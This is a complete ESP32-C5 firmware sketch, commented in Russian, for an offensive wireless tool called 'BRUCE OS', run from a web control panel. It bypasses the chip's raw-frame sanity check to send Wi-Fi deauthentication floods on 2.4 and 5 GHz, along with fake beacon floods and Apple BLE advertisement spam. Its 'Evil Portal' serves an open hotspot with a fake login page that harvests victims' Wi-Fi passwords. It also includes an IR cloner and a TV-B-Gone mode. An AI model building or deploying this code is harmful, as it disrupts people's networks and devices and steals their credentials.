#include <IRremote.hpp>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <NimBLEDevice.h>
#include "esp_wifi.h"
#include "esp_wifi_types.h"

// --- МАГИЧЕСКАЯ ФУНКЦИЯ ДЛЯ РАЗБЛОКИРОВКИ ДЕАУТА ---
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t, int32_t) {
    return 0; 
}

// --- ПИНЫ ESP32-C5 SUPERMINI ---
#define IR_RX_PIN    1
#define IR_TX_PIN    0
#define BTN_NEXT     12  // Кнопка 1: Листать слоты (RXD)
#define BTN_SEL      11  // Кнопка 2: Выстрел / Длинное = TV-B-Gone (TXD)
#define BTN_VGND     10  // Виртуальный минус для кнопок

WebServer server(80);
DNSServer dnsServer;
Preferences prefs;

String lastStatus = "BRUCE OS C5 GOTOV K RABOTE";
String activeMode = "IDLE";
String portalPass = "";
String currentSsid = "";
int activeSlot = 0;

struct SavedIR {
  char title[12];
  char sub[24];
  IRData data;
  bool valid;
};

#define MAX_SLOTS 10
SavedIR slots[MAX_SLOTS];
int slotCount = 0;

struct TvCode {
  const char* brand;
  uint8_t proto;
  uint16_t addr;
  uint16_t cmd;
};

const TvCode tvCodes[] = {
  {"SAMSUNG", 2, 0x0707, 0x02},
  {"LG TV",   1, 0x04,   0x08},
  {"SONY",    3, 0x01,   0x15},
  {"XIAOMI",  1, 0x00FF, 0x00},
  {"PHILIPS", 1, 0x00,   0x0C},
  {"TCL/BBK", 1, 0x00BF, 0x00},
  {"HISENSE", 1, 0x00BF, 0x0D},
  {"TOSHIBA", 1, 0x40BF, 0x12},
  {"SUPRA",   1, 0x00FF, 0x12},
  {"MYSTERY", 1, 0x00FF, 0x48}
};
const int TV_COUNT = sizeof(tvCodes) / sizeof(tvCodes[0]);

bool beaconRunning = false;
bool bleRunning = false;
bool portalRunning = false;
bool deauthRunning = false; // <--- НОВЫЙ ФЛАГ ДЕАУТА

unsigned long packetCounter = 0;
unsigned long lastBeaconTick = 0;
unsigned long lastBleTick = 0;
unsigned long lastDeauthTick = 0; // <--- ТАЙМЕР ДЕАУТА

NimBLEAdvertising *pBleAdv = nullptr;

// --- ГЕНЕРАТОР СЛУЧАЙНЫХ ИМЁН СЕТЕЙ ---
String genRandomSsid(bool forPortal = false) {
  const char charset[] = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
  const char* prefixesFlood[] = {"WiFi_", "Free_WiFi_", "Guest_", "Starlink_", "5G_Net_", "Router_"};
  const char* prefixesPortal[] = {"Free_WiFi_", "Guest_WiFi_", "Public_Hotspot_", "Metro_Free_", "Cafe_WiFi_"};
  String s = forPortal ? prefixesPortal[random(0, 5)] : prefixesFlood[random(0, 6)];
  int len = forPortal ? 4 : 8;
  for (int i = 0; i < len; i++) {
    s += charset[random(0, sizeof(charset) - 1)];
  }
  return s;
}

void saveToFlash() {
  prefs.begin("bruce_ir", false);
  prefs.putInt("count", slotCount);
  prefs.putBytes("slots", slots, sizeof(slots));
  prefs.end();
}

void loadFromFlash() {
  prefs.begin("bruce_ir", true);
  slotCount = prefs.getInt("count", 0);
  if (slotCount < 0 || slotCount > MAX_SLOTS) slotCount = 0;
  if (slotCount > 0) prefs.getBytes("slots", slots, sizeof(slots));
  prefs.end();
}

void clearFlash() {
  slotCount = 0;
  activeSlot = 0;
  memset(slots, 0, sizeof(slots));
  prefs.begin("bruce_ir", false);
  prefs.clear();
  prefs.end();
}

void stopAllModes() {
  bool needRestoreAp = portalRunning;
  beaconRunning = false;
  deauthRunning = false; // Останавливаем деаут
  
  if (bleRunning) {
    if (pBleAdv) pBleAdv->stop();
    NimBLEDevice::deinit(false);
    pBleAdv = nullptr;
    bleRunning = false;
  }
  if (portalRunning) {
    dnsServer.stop();
    portalRunning = false;
  }
  if (needRestoreAp) {
    WiFi.softAP("BRUCE-C5", "12345678");
  }
  currentSsid = "";
  activeMode = "IDLE";
}

void recordSignal() {
  stopAllModes();
  if (slotCount >= MAX_SLOTS) {
    lastStatus = "PAMYAT POLNA [10/10]!";
    return;
  }
  IrReceiver.resume();
  unsigned long start = millis();
  while (millis() - start < 8000) {
    if (IrReceiver.decode()) {
      if (IrReceiver.decodedIRData.protocol == UNKNOWN || IrReceiver.decodedIRData.numberOfBits == 0) {
        IrReceiver.resume();
        lastStatus = "OSHIBKA: NEIZVESTNYY SIGNAL";
        return;
      }
      slots[slotCount].data = IrReceiver.decodedIRData;
      slots[slotCount].valid = true;
      String proto = getProtocolString(IrReceiver.decodedIRData.protocol);
      proto.toUpperCase();
      if (proto.length() > 8) proto = proto.substring(0, 8);
      strncpy(slots[slotCount].title, proto.c_str(), sizeof(slots[slotCount].title) - 1);
      slots[slotCount].title[sizeof(slots[slotCount].title) - 1] = '\0';
      snprintf(slots[slotCount].sub, sizeof(slots[slotCount].sub), "CMD: 0x%X (%db)",
               (unsigned int)IrReceiver.decodedIRData.command, IrReceiver.decodedIRData.numberOfBits);

      activeSlot = slotCount;
      slotCount++;
      saveToFlash();
      IrReceiver.resume();
      lastStatus = "SOHRANENO: " + String(slots[activeSlot].title);
      return;
    }
    delay(20);
  }
  lastStatus = "TAYMAUT 8s";
}

void sendSignal(int idx) {
  if (idx < 0 || idx >= slotCount || !slots[idx].valid) return;
  activeSlot = idx;
  IrSender.write(&slots[idx].data, 3);
  lastStatus = "IR FIRE -> [" + String(idx + 1) + "] " + String(slots[idx].title);
}

void runTvBGone() {
  stopAllModes();
  for (int i = 0; i < TV_COUNT; i++) {
    if (tvCodes[i].proto == 1) IrSender.sendNEC(tvCodes[i].addr, tvCodes[i].cmd, 2);
    else if (tvCodes[i].proto == 2) IrSender.sendSamsung(tvCodes[i].addr, tvCodes[i].cmd, 2);
    else if (tvCodes[i].proto == 3) IrSender.sendSony(tvCodes[i].addr, tvCodes[i].cmd, 3, 12);
    delay(180);
  }
  lastStatus = "TV-B-GONE: ATAKOVANO 10 TV!";
}

String scanWifiJson() {
  int n = WiFi.scanNetworks();
  String res = "[";
  for (int i = 0; i < n; i++) {
    if (i > 0) res += ",";
    String s = WiFi.SSID(i);
    s.replace("\"", "'");
    if (s.length() == 0) s = "<HIDDEN>";
    int ch = WiFi.channel(i);
    res += "{\"ssid\":\"" + s + "\",\"ch\":" + String(ch) +
           ",\"band\":\"" + String(ch > 14 ? "5G" : "2.4G") +
           "\",\"rssi\":" + String(WiFi.RSSI(i)) + "}";
  }
  res += "]";
  WiFi.scanDelete();
  return res;
}

// --- HTML СТРАНИЦА ---
String buildHtml() {
  String h = R"rawliteral(<!DOCTYPE html><html><head><meta charset='utf-8'>
<meta name='viewport' content='width=device-width,initial-scale=1,maximum-scale=1'>
<title>BRUCE OS // ESP32-C5</title>
<style>
:root{--bg:#09090b;--card:#141419;--pri:#ff6a00;--txt:#f4f4f6;--mut:#8e8e98;--red:#ff3b30;--grn:#30d158;}
*{box-sizing:border-box;font-family:'Courier New',monospace;}
body{background:var(--bg);color:var(--txt);margin:0;padding:12px;max-width:520px;margin:auto;}
.top{background:linear-gradient(135deg,#ff6a00,#ff9500);color:#000;padding:12px 14px;border-radius:12px;display:flex;align-items:center;justify-content:space-between;box-shadow:0 4px 20px rgba(255,106,0,.35);}
.top h1{margin:0;font-size:18px;letter-spacing:1px;font-weight:900;}
.badge{background:#000;color:var(--pri);padding:3px 8px;border-radius:6px;font-size:11px;font-weight:bold;}
.oled{background:#050811;border:2px solid #2b354f;border-radius:12px;padding:12px;margin:12px 0;box-shadow:inset 0 0 18px rgba(0,180,255,.15);}
.oled-top{color:#ffd60a;font-size:12px;font-weight:bold;border-bottom:1px solid #1e2942;padding-bottom:6px;margin-bottom:8px;display:flex;justify-content:space-between;}
.oled-body{color:#38bdf8;font-size:14px;font-weight:bold;min-height:38px;display:flex;align-items:center;gap:10px;}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin:12px 0;}
.tile{background:var(--card);border:1.5px solid #272730;border-radius:12px;padding:12px;text-align:left;color:var(--txt);text-decoration:none;display:flex;flex-direction:column;gap:6px;cursor:pointer;}
.tile:active{transform:scale(.97);border-color:var(--pri);}
.tile.on{border-color:var(--grn);box-shadow:0 0 14px rgba(48,209,88,.25);}
.tile svg{width:24px;height:24px;stroke:var(--pri);fill:none;stroke-width:2;}
.tile b{font-size:13px;color:#fff;}
.tile span{font-size:11px;color:var(--mut);}
.sec-title{color:var(--pri);font-size:13px;font-weight:bold;margin:14px 0 8px;display:flex;justify-content:space-between;align-items:center;}
.btn-full{display:block;width:100%;padding:13px;background:var(--pri);color:#000;font-weight:900;border:none;border-radius:10px;text-align:center;text-decoration:none;font-size:14px;margin-bottom:10px;}
.slot{background:var(--card);border:1.5px solid #272730;border-radius:10px;padding:10px 12px;margin-bottom:8px;display:flex;justify-content:space-between;align-items:center;}
.slot.sel{border-color:var(--pri);}
.fire{background:var(--pri);color:#000;padding:8px 14px;border-radius:8px;text-decoration:none;font-weight:900;font-size:13px;}
.scan-box{background:var(--card);border:1px solid #272730;border-radius:10px;padding:10px;margin-top:8px;display:none;}
.net{display:flex;justify-content:space-between;align-items:center;padding:7px 0;border-bottom:1px solid #222;font-size:12px;}
</style></head><body>

<div class='top'>
  <div><h1>BRUCE OS</h1><div style='font-size:11px;font-weight:bold'>ESP32-C5 DUAL-BAND</div></div>
  <span class='badge'>2.4 + 5 GHz</span>
</div>

<div class='oled'>
  <div class='oled-top'><span>MODE: )rawliteral" + activeMode + R"rawliteral(</span><span>PKTS: <b id='pkts'>)rawliteral" + String(packetCounter) + R"rawliteral(</b></span></div>
  <div class='oled-body'>
    <div>)rawliteral" + lastStatus + (portalPass.length() > 0 ? "<br><span style='color:#30d158'>PASS: " + portalPass + "</span>" : "") + R"rawliteral(</div>
  </div>
</div>

<div class='grid'>
  <div class='tile' onclick='scanWifi()'>
    <svg viewBox='0 0 24 24'><path d='M5 12.55a11 11 0 0 1 14.08 0M1.42 9a16 16 0 0 1 21.16 0M8.53 16.11a6 6 0 0 1 6.95 0M12 20h.01'/></svg>
    <b>WIFI SCANNER</b><span>Scan 2.4 & 5 GHz</span>
  </div>
  <a class='tile )rawliteral" + String(beaconRunning ? "on" : "") + R"rawliteral(' href='/beacon'>
    <svg viewBox='0 0 24 24'><circle cx='12' cy='12' r='2'/><path d='M16.24 7.76a6 6 0 0 1 0 8.49m-8.48-.01a6 6 0 0 1 0-8.49m11.31-2.82a10 10 0 0 1 0 14.14m-14.14 0a10 10 0 0 1 0-14.14'/></svg>
    <b>BEACON FLOOD</b><span>)rawliteral" + String(beaconRunning ? "ACTIVE (TAP STOP)" : "Raw 802.11 Flood") + R"rawliteral(</span>
  </a>
  <a class='tile )rawliteral" + String(deauthRunning ? "on" : "") + R"rawliteral(' href='/deauth'>
    <svg viewBox='0 0 24 24'><path d='M18.36 6.64a9 9 0 1 1-12.73 0M12 2v10'/></svg>
    <b>DEAUTH FLOOD</b><span>)rawliteral" + String(deauthRunning ? "ACTIVE (TAP STOP)" : "Deauth Attack") + R"rawliteral(</span>
  </a>
  <a class='tile )rawliteral" + String(bleRunning ? "on" : "") + R"rawliteral(' href='/ble'>
    <svg viewBox='0 0 24 24'><polyline points='6.5 6.5 17.5 17.5 12 23 12 1 17.5 6.5 6.5 17.5'/></svg>
    <b>BLE SPAM</b><span>)rawliteral" + String(bleRunning ? "ACTIVE (TAP STOP)" : "iOS/Android Spam") + R"rawliteral(</span>
  </a>
  <a class='tile )rawliteral" + String(portalRunning ? "on" : "") + R"rawliteral(' href='/portal'>
    <svg viewBox='0 0 24 24'><rect x='3' y='11' width='18' height='11' rx='2'/><path d='M7 11V7a5 5 0 0 1 10 0v4'/></svg>
    <b>EVIL PORTAL</b><span>)rawliteral" + String(portalRunning ? "ACTIVE: " + currentSsid : "Captive Portal") + R"rawliteral(</span>
  </a>
</div>

<div id='scanBox' class='scan-box'></div>

<div class='sec-title'><span>IR CLONER & TV-B-GONE</span><span>[)rawliteral" + String(slotCount) + R"rawliteral(/10]</span></div>
<div style='display:grid;grid-template-columns:1fr 1fr;gap:8px;'>
  <a class='btn-full' href='/rec'>[+] ZAPISAT PULT</a>
  <a class='btn-full' style='background:#1c1c24;color:var(--pri);border:1.5px solid var(--pri);' href='/tvbgone'>[!] TV-B-GONE</a>
</div>
)rawliteral";

  for (int i = 0; i < slotCount; i++) {
    h += "<div class='slot " + String(i == activeSlot ? "sel" : "") + "'>";
    h += "<div><b>" + String(i + 1) + ". " + String(slots[i].title) + "</b><br>";
    h += "<span style='font-size:11px;color:var(--mut)'>" + String(slots[i].sub) + "</span></div>";
    h += "<a class='fire' href='/fire?id=" + String(i) + "'>FIRE</a></div>";
  }

  if (slotCount > 0) {
    h += "<a class='btn-full' style='background:transparent;color:var(--red);border:1px solid var(--red);margin-top:8px;' href='/clear'>[X] OCHISTIT SLOTY</a>";
  }

  h += R"rawliteral(<script>
function scanWifi(){
  const b=document.getElementById('scanBox');
  b.style.display='block';
  b.innerHTML='<div style="color:#ff6a00">Skaniruyu 2.4GHz + 5GHz...</div>';
  fetch('/scan').then(r=>r.json()).then(d=>{
    if(!d.length){b.innerHTML='Setey ne naydeno';return;}
    b.innerHTML=d.map(function(n){return "<div class='net'><b>"+n.ssid+"</b><span>"+n.band+" CH:"+n.ch+" ("+n.rssi+"dBm)</span></div>";}).join('');
  });
}
setInterval(function(){
  fetch('/stat').then(r=>r.text()).then(t=>{
    const el=document.getElementById('pkts');
    if(el) el.innerText=t;
  }).catch(()=>{});
}, 1200);
</script></body></html>)rawliteral";
  return h;
}

void sendRawBeacon(const char* ssid, uint8_t ch) {
  uint8_t packet[128] = {
    0x80, 0x00, 0x00, 0x00,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xde, 0xad, 0xbe, 0xef, 0x00, 0x00,
    0xde, 0xad, 0xbe, 0xef, 0x00, 0x00,
    0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x64, 0x00, 0x31, 0x04, 0x00
  };

  for (int i = 0; i < 6; i++) {
    uint8_t r = random(1, 254);
    if (i == 0) r = (r & 0xFE) | 0x02;
    packet[10 + i] = r;
    packet[16 + i] = r;
  }

  uint8_t ssidLen = strlen(ssid);
  if (ssidLen > 32) ssidLen = 32;
  packet[37] = ssidLen;
  memcpy(&packet[38], ssid, ssidLen);

  int pos = 38 + ssidLen;
  uint8_t tail[] = {
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,
    0x03, 0x01, ch
  };
  memcpy(&packet[pos], tail, sizeof(tail));
  pos += sizeof(tail);

  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  esp_wifi_80211_tx(WIFI_IF_AP, packet, pos, false);
}

// --- ОТПРАВКА DEAUTH КАДРА ---
void sendDeauthFrame(uint8_t ch) {
  uint8_t deauth_frame[26] = {
    0xc0, 0x00, 0x3a, 0x01, // Frame Control, Duration
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // Destination (Broadcast)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (fill random)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID (fill random)
    0xf0, 0xff, 0x02, 0x00  // Seq, Reason Code
  };

  // Генерируем случайный MAC для источника и BSSID
  for (int i = 0; i < 6; i++) {
    uint8_t r = random(1, 254);
    if (i == 0) r = (r & 0xFE) | 0x02;
    deauth_frame[10 + i] = r; // Source
    deauth_frame[16 + i] = r; // BSSID
  }

  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, sizeof(deauth_frame), false);
}

void tickBackgroundModes() {
  if (beaconRunning && millis() - lastBeaconTick >= 40) {
    lastBeaconTick = millis();
    String rnd = genRandomSsid(false);
    uint8_t ch = random(1, 13); // Бекон на 2.4ГГц (5ГГц сложнее для беконов)
    sendRawBeacon(rnd.c_str(), ch);
    packetCounter++;
  }

  // --- ЦИКЛ ДЕАУТА ---
  if (deauthRunning && millis() - lastDeauthTick >= 5) {
    lastDeauthTick = millis();
    // Перебираем каналы: 1-13 (2.4G), затем 36, 40, 44... (5G)
    static uint8_t ch = 1;
    ch++;
    if (ch > 13) {
        ch = 36; // Переход на 5 ГГц
    }
    if (ch > 165) {
        ch = 1; // Возврат на 2.4 ГГц
    }
    
    sendDeauthFrame(ch);
    packetCounter++;
  }

  if (bleRunning && pBleAdv && millis() - lastBleTick >= 80) {
    lastBleTick = millis();
    pBleAdv->stop();

    ble_addr_t randAddr;
    randAddr.type = BLE_ADDR_RANDOM;
    for (int i = 0; i < 6; i++) randAddr.val[i] = random(1, 254);
    randAddr.val[5] |= 0xC0;
    ble_hs_id_set_rnd(randAddr.val);

    const uint8_t models[] = {0x0e, 0x02, 0x0a, 0x14, 0x0f, 0x06};
    uint8_t appleData[] = {
      0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, models[random(0, 6)],
      0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45,
      0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
    };
    NimBLEAdvertisementData advData;
    advData.addData(appleData, sizeof(appleData));
    pBleAdv->setAdvertisementData(advData);
    pBleAdv->start();
    packetCounter++;
  }

  if (portalRunning) {
    dnsServer.processNextRequest();
  }
}

void sendCaptivePage() {
  if (server.hasArg("pass") && server.arg("pass").length() > 0) {
    portalPass = server.arg("pass");
    lastStatus = "PEREHVACHEN PAROL!";
    server.send(200, "text/html",
      "<html><body style='background:#0b0b0d;color:#30d158;font-family:sans-serif;text-align:center;padding:40px'>"
      "<h2>Connected!</h2><p style='color:#aaa'>Verifying network session...</p></body></html>");
    return;
  }
  String p = "<html><head><meta name='viewport' content='width=device-width,initial-scale=1'></head>"
             "<body style='background:#0b0b0d;color:#f4f4f6;font-family:sans-serif;text-align:center;padding:30px'>"
             "<div style='max-width:340px;margin:auto;background:#141419;padding:24px;border-radius:14px;border:1px solid #272730'>"
             "<h2 style='color:#ff6a00;margin-top:0'>Wi-Fi Authentication</h2>"
             "<p style='font-size:13px;color:#8e8e98'>Enter network password for <b>" + currentSsid + "</b> to continue:</p>"
             "<form action='/login' method='POST'>"
             "<input type='password' name='pass' placeholder='Password' required style='width:100%;padding:12px;border-radius:8px;border:1px solid #333;background:#09090b;color:#fff;font-size:16px;box-sizing:border-box'><br><br>"
             "<button type='submit' style='width:100%;padding:12px;background:#ff6a00;color:#000;border:none;border-radius:8px;font-weight:bold;font-size:15px'>SIGN IN</button>"
             "</form></div></body></html>";
  server.send(200, "text/html", p);
}

void setup() {
  pinMode(BTN_VGND, OUTPUT);
  digitalWrite(BTN_VGND, LOW);
  pinMode(BTN_NEXT, INPUT_PULLUP);
  pinMode(BTN_SEL, INPUT_PULLUP);

  randomSeed(esp_random());
  loadFromFlash();

  IrReceiver.begin(IR_RX_PIN, DISABLE_LED_FEEDBACK);
  IrSender.begin(IR_TX_PIN);

  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("BRUCE-C5", "12345678");

  server.on("/", []() {
    if (portalRunning) sendCaptivePage();
    else server.send(200, "text/html", buildHtml());
  });
  server.on("/login", sendCaptivePage);

  server.on("/generate_204", sendCaptivePage);
  server.on("/gen_204", sendCaptivePage);
  server.on("/hotspot-detect.html", sendCaptivePage);
  server.on("/library/test/success.html", sendCaptivePage);
  server.on("/connecttest.txt", sendCaptivePage);
  server.on("/ncsi.txt", sendCaptivePage);

  server.on("/stat", []() { server.send(200, "text/plain", String(packetCounter)); });
  server.on("/scan", []() { server.send(200, "application/json", scanWifiJson()); });

  server.on("/beacon", []() {
    if (beaconRunning) {
      stopAllModes();
      lastStatus = "BEACON FLOOD OSTANOVLEN";
    } else {
      stopAllModes();
      packetCounter = 0;
      beaconRunning = true;
      activeMode = "BEACON FLOOD";
      lastStatus = "802.11 FLOOD IDET!";
    }
    server.sendHeader("Location", "/");
    server.send(303);
  });

  // --- НОВЫЙ РОУТ ДЛЯ ДЕАУТА ---
  server.on("/deauth", []() {
    if (deauthRunning) {
      stopAllModes();
      lastStatus = "DEAUTH OSTANOVLEN";
    } else {
      stopAllModes();
      packetCounter = 0;
      deauthRunning = true;
      activeMode = "DEAUTH FLOOD";
      lastStatus = "DEAUTH FLOOD IDET!";
    }
    server.sendHeader("Location", "/");
    server.send(303);
  });

  server.on("/ble", []() {
    if (bleRunning) {
      stopAllModes();
      lastStatus = "BLE SPAM OSTANOVLEN";
    } else {
      stopAllModes();
      packetCounter = 0;
      NimBLEDevice::init("");
      NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
      pBleAdv = NimBLEDevice::getAdvertising();
      bleRunning = true;
      activeMode = "BLE SPAM";
      lastStatus = "APPLE/BLE SPAM IDET!";
    }
    server.sendHeader("Location", "/");
    server.send(303);
  });

  server.on("/portal", []() {
    if (portalRunning) {
      stopAllModes();
      lastStatus = "EVIL PORTAL ZAKRYT";
      server.sendHeader("Location", "/");
      server.send(303);
    } else {
      stopAllModes();
      portalPass = "";
      currentSsid = genRandomSsid(true);
      WiFi.softAP(currentSsid.c_str());
      dnsServer.setErrorReplyCode(DNSReplyCode::NoError);
      dnsServer.start(53, "*", WiFi.softAPIP());
      portalRunning = true;
      activeMode = "EVIL PORTAL";
      lastStatus = "PORTAL: " + currentSsid;
      server.send(200, "text/html",
        "<html><body style='background:#09090b;color:#ff6a00;font-family:monospace;text-align:center;padding:30px'>"
        "<h2>EVIL PORTAL AKTIVEN!</h2><p style='color:#fff'>Otkrytaya set: <b>" + currentSsid + "</b></p>"
        "<p style='color:#38bdf8'>Kogda zhertva vvedet parol, nazhmi TXD na plate dlya vozvrata v BRUCE-C5.</p></body></html>");
    }
  });

  server.onNotFound([]() {
    if (portalRunning) sendCaptivePage();
    else {
      server.sendHeader("Location", "/");
      server.send(303);
    }
  });

  server.on("/rec", []() { recordSignal(); server.sendHeader("Location", "/"); server.send(303); });
  server.on("/tvbgone", []() { runTvBGone(); server.sendHeader("Location", "/"); server.send(303); });
  server.on("/fire", []() {
    if (server.hasArg("id")) sendSignal(server.arg("id").toInt());
    server.sendHeader("Location", "/");
    server.send(303);
  });
  server.on("/clear", []() {
    clearFlash();
    lastStatus = "VSE SLOTY OCHISHENY";
    server.sendHeader("Location", "/");
    server.send(303);
  });

  server.begin();
}

void loop() {
  server.handleClient();
  tickBackgroundModes();

  if (digitalRead(BTN_NEXT) == LOW) {
    delay(40);
    if (digitalRead(BTN_NEXT) == LOW) {
      if (slotCount > 0) {
        activeSlot = (activeSlot + 1) % slotCount;
        lastStatus = "VYBRAN SLOT [" + String(activeSlot + 1) + "]: " + String(slots[activeSlot].title);
      }
      while (digitalRead(BTN_NEXT) == LOW) delay(10);
    }
  }

  if (digitalRead(BTN_SEL) == LOW) {
    delay(40);
    if (digitalRead(BTN_SEL) == LOW) {
      if (beaconRunning || portalRunning || bleRunning || deauthRunning) { // Добавил deauthRunning
        stopAllModes();
        lastStatus = "REZHIM OSTANOVLEN KNOPKOY";
      } else {
        unsigned long t0 = millis();
        bool longPress = false;
        while (digitalRead(BTN_SEL) == LOW) {
          if (millis() - t0 > 700) { longPress = true; break; }
          delay(10);
        }
        if (longPress) {
          runTvBGone();
        } else {
          if (slotCount > 0) sendSignal(activeSlot);
          else runTvBGone();
        }
      }
      while (digitalRead(BTN_SEL) == LOW) delay(10);
    }
  }
}
